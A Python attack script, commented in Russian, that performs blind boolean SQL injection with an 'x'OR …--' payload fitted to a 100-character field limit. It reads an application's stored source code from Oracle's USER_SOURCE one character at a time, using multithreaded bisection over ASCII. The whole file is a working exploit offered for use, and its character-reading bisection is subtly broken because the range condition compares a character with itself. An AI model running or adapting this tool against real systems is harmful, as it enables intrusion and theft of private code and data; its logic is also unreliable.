"""Чтение строки исходника приложения по короткому адресу.

Адрес строки — (SELECT TEXT FROM USER_SOURCE WHERE LINE=n AND INSTR(TEXT,'T')!=0):
69 знаков при односимвольном токене. Однозначность строки проверяется
отдельно: условие по LINE=520 истинно сразу для 21 объекта, и только
дополнительный INSTR оставляет одну строку.

Символ читается монотонным условием (диапазон), поэтому нужен короткий
адрес: SUBSTR(<адрес>,<позиция>,1) BETWEEN 'A' AND 'M' — 100 знаков
вместе с обвязкой поля, ровно в лимит. Знак определяется бисекцией по
ASCII (32..126), 7 проб на знак. Конец строки — условием
SUBSTR(<адрес>,N,1) IS NULL, оно монотонно.

    python3 fast_src.py 520 UNP
"""
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def check(cond, anchored=False):
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B): %s' % (payload_len(cond), cond))
    return truth(cond, anchored=anchored)


def addr(line, token):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def unique(line, token):
    """Ровно одна строка с данным LINE и токеном?"""
    cond = ("(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)"
            " BETWEEN 1 AND 1" % (line, token))
    return check(cond)


def line_length(base):
    """Длина строки: бисекция по условию SUBSTR(...,N,1) IS NULL."""
    lo, hi = 1, 400
    while lo < hi:
        mid = (lo + hi) // 2
        cond = "SUBSTR(%s,%d,1) IS NULL" % (base, mid)
        if payload_len(cond) <= LIMIT and check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo - 1


def char_at(base, pos):
    """Знак в позиции: бисекция по ASCII диапазонным условием."""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        cond = "SUBSTR(%s,%d,1) BETWEEN '%s' AND '%s'" % (base, pos, chr(mid), chr(mid))
        if payload_len(cond) > LIMIT:
            hi = mid - 1
            continue
        if check(cond):
            hi = mid
        else:
            lo = mid + 1
    return chr(lo)


def read_line(line, token, workers=24, progress=None):
    """Полный текст строки исходника."""
    base = addr(line, token)
    length = line_length(base)
    if progress:
        progress('длина строки %d: %d' % (line, length))
    chars = [None] * length

    def one(pos):
        return pos, char_at(base, pos)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos, ch in pool.map(one, range(1, length + 1)):
            chars[pos - 1] = ch
    return ''.join(chars)


def main():
    line = int(sys.argv[1])
    token = sys.argv[2]
    if not unique(line, token):
        print('строка неоднозначна: %s' % token, file=sys.stderr)
        sys.exit(1)
    text = read_line(line, token, progress=lambda m: print(m, file=sys.stderr, flush=True))
    print(text)


if __name__ == '__main__':
    main()
